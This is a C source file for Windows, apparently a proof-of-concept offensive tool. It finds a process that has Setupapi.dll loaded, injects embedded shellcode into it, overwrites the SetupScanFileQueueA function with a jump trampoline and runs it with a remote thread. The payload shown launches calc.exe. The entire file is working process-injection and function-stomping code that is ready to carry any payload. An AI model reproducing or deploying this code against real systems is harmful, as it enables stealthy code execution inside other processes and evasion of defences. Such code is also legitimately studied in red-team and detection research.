#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <SetupAPI.h>

#pragma comment(lib, "SetupAPI.lib")

#define TARGET_MODULE   L"Setupapi.dll"
#define TARGET_FUNCTION L"SetupScanFileQueueA"


unsigned char buf[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xcd\x64\x9f\x68\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";


BOOL GetProcessHandleByModule(IN LPCWSTR pFuncName, IN LPCWSTR pModName, OUT HANDLE* hProc, OUT DWORD* dwPid, OUT PVOID* pModuleBase, OUT LPWSTR pProcName) {

	// Required Vars
	BOOL bResult = FALSE;
	HANDLE hSnap = NULL, hProcSnap = NULL;
	PROCESSENTRY32W pe32 = { .dwSize = sizeof(PROCESSENTRY32W) };
	MODULEENTRY32W me32 = { .dwSize = sizeof(MODULEENTRY32W) };

	// Initialize Output Variables
	*hProc = NULL;
	*dwPid = 0;

	// Create A Process Snap Shot
	if ((hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == INVALID_HANDLE_VALUE) {
		printf("[!] Process Snapshot Failed With Error: %ld\n", GetLastError());
		goto _END_OF_FUNC;
	}

	// Fill The PE struct With First Value
	if (!Process32First(hProcSnap, &pe32)) {
		printf("[!] Process Enumeration Failed\n");
		goto _END_OF_FUNC;
	}

	// Start Process Loop
	do {

		// Create A Module Snapshot For Each Process
		hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, pe32.th32ProcessID);
		if (hSnap == ERROR_ACCESS_DENIED || hSnap == INVALID_HANDLE_VALUE) {
			continue;
		}

		// Fill The ME Struct With The First value
		if (!Module32FirstW(hSnap, &me32)) {
			printf("[!] Failed Enumerating Modules With Error: %ld\n", GetLastError());
			goto _END_OF_FUNC;
		}

		// Start Looping Through Modules Per Process
		do {

			// Compare Module Name With Provided Module Name, No Match = Break
			if ((lstrcmpiW(pModName, me32.szModule) == 0 && 
				me32.th32ProcessID != GetCurrentProcessId() && 
				lstrcmpiW(L"explorer.exe", pe32.szExeFile) != 0)) 
			{
				if ((*hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, me32.th32ProcessID)) == NULL) {
					printf("[!] Failed Opening Process With PID: %d, Moving On\n", (int)me32.th32ProcessID);
					break;
				}

				// If Handle Obtained
				*dwPid = me32.th32ProcessID;
				*pModuleBase = me32.modBaseAddr;
				lstrcpyW(pProcName, pe32.szExeFile);
				bResult = TRUE;
				goto _END_OF_FUNC;
			}

		} while (Module32NextW(hSnap, &me32));

	} while (Process32NextW(hProcSnap, &pe32));

	printf("[!] Failed Finding A Valid Process\n");

_END_OF_FUNC:
	if (hSnap) CloseHandle(hSnap);
	if (hProcSnap) CloseHandle(hProcSnap);
	return bResult;
}

BOOL RemoteInjection(IN HANDLE hProc, IN PBYTE pbShellcode, IN SIZE_T stShellcode, OUT PBYTE* pbAlloc, OUT SIZE_T* bytesWritten) {

	PBYTE pTemp = NULL;
	SIZE_T szWritten = 0;
	DWORD oldProtect = 0x00;

	if ((pTemp = VirtualAllocEx(hProc, NULL, stShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)) == NULL) {
		printf("[!] VirtualAllocEx Failed With Error: %ld\n", GetLastError());
		return FALSE;
	}

	printf("[+] Memory Allocated At: 0x%p\n", pTemp);

	if (!(WriteProcessMemory(hProc, pTemp, pbShellcode, stShellcode, &szWritten))) {
		printf("[!] Write Process Memory Failed With Error: %ld\n", GetLastError());
		VirtualFreeEx(hProc, pTemp, 0, MEM_RELEASE);
		return FALSE;
	}

	printf("[+] Successfully Wrote %d Bytes\n", (int)szWritten);

	RtlSecureZeroMemory(pbShellcode, stShellcode);

	if (!(VirtualProtectEx(hProc, pTemp, stShellcode, PAGE_EXECUTE_READ, &oldProtect))) {
		printf("[!] VirtualProtectEx Failed With Error: %ld\n", GetLastError());
		VirtualFreeEx(hProc, pTemp, 0, MEM_RELEASE);
		return FALSE;
	}

	*pbAlloc = pTemp;
	*bytesWritten = szWritten;
	return TRUE;
}

BOOL WriteTrampoline(IN HANDLE hProc, IN PVOID pJumpAddress, IN PVOID pStompAddress) {
	
	BYTE Trampoline[12] = {
		0x48, 0xB8,                                         // mov rax,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,     // <imm64 patched below>
		0xFF, 0xE0                                          // jmp rax
	};

	DWORD oldProtect = 0x00;
	SIZE_T bytesWritten = 0;

	// Write The Address Of Shellcode Into The Trampoline
	*(PVOID*)&Trampoline[2] = pJumpAddress;

	// Print Jump Address In Reverse Due To Little Endian
	printf("[+] Trampoline Jump Address: 0x");
	for (size_t i = 9; i > 2; i--) {
		printf("%02X", Trampoline[i]);
	}
	printf("\n");

	// Change Protection On Target Function Address Space
	if (!(VirtualProtectEx(hProc, pStompAddress, sizeof(Trampoline), PAGE_READWRITE, &oldProtect))) {
		printf("[!] VirtualProtectEx Failed With Error: %ld", GetLastError());
		return FALSE;
	}

	printf("[+] Press Enter To Stomp %ls\n", TARGET_FUNCTION);
	getchar();

	// Overwrite Function Address Space With The Trampoline
	if (!(WriteProcessMemory(hProc, pStompAddress, Trampoline, sizeof(Trampoline), &bytesWritten))) {
		printf("[!] Failed Stomping Function With Error: %ld\n", GetLastError());
		return FALSE;
	}

	printf("[+] Stomp Successful, 0x%p Now Contains Jump Instuctions\n", pStompAddress);

	// Revert Function Address Space Back To Normal
	if (!(VirtualProtectEx(hProc, pStompAddress, sizeof(Trampoline), PAGE_EXECUTE_READ, &oldProtect))) {
		printf("[!] VirtualProtectEx Failed With Error: %ld", GetLastError());
		return FALSE;
	}

	return TRUE;

}

int main() {

	HANDLE hProc = NULL, hThread = NULL;
	DWORD dwPid = 0x00;
	SIZE_T bytesWritten = 0;
	PBYTE pShellcode = NULL;
	PVOID pModBase = NULL;
	WCHAR ProcName[MAX_PATH] = {0};

	printf("[INFO] Searching For Process Using %ls ...\n", TARGET_MODULE);

	if (!GetProcessHandleByModule(L"SetupScanFileQueueA", TARGET_MODULE, &hProc, &dwPid, &pModBase, &ProcName)) {
		return -1;
	}
	printf("[+] Found Target Process:\n");
	printf("    Process Name     : %ls\n", ProcName);
	printf("    Process PID      : %d\n", (int)dwPid);
	printf("    Module Base      : 0x%p\n", pModBase);
	printf("    Function Address : 0x%p\n", &SetupScanFileQueueA);
	printf("\n[+] Press Enter Too Write Shellcode Into Process %ls\n", ProcName);
	getchar();

	if (!RemoteInjection(hProc, buf, sizeof(buf), &pShellcode, &bytesWritten)) {
		return -1;
	}

	printf("[+] Press Enter To Write Trampoline Into \"SetupScanFileQueueA\"\n");
	getchar();

	if (!WriteTrampoline(hProc, pShellcode, &SetupScanFileQueueA)) {
		return -1;
	}

	printf("[+] Press Enter To Execute Jump Instructions At: 0x%p\n", &SetupScanFileQueueA);
	getchar();

	if ((hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)&SetupScanFileQueueA, NULL, 0, NULL)) == NULL) {
		printf("[!] Failed Creating Thread With Error: %ld\n", GetLastError());
		return -1;
	}

	WaitForSingleObject(hThread, INFINITE);

	printf("[+] Press Enter To Exit...\n");
	getchar();

	if (pShellcode) VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
	if (hProc) CloseHandle(hProc);
	if (hThread) CloseHandle(hThread);
	return 0;
}
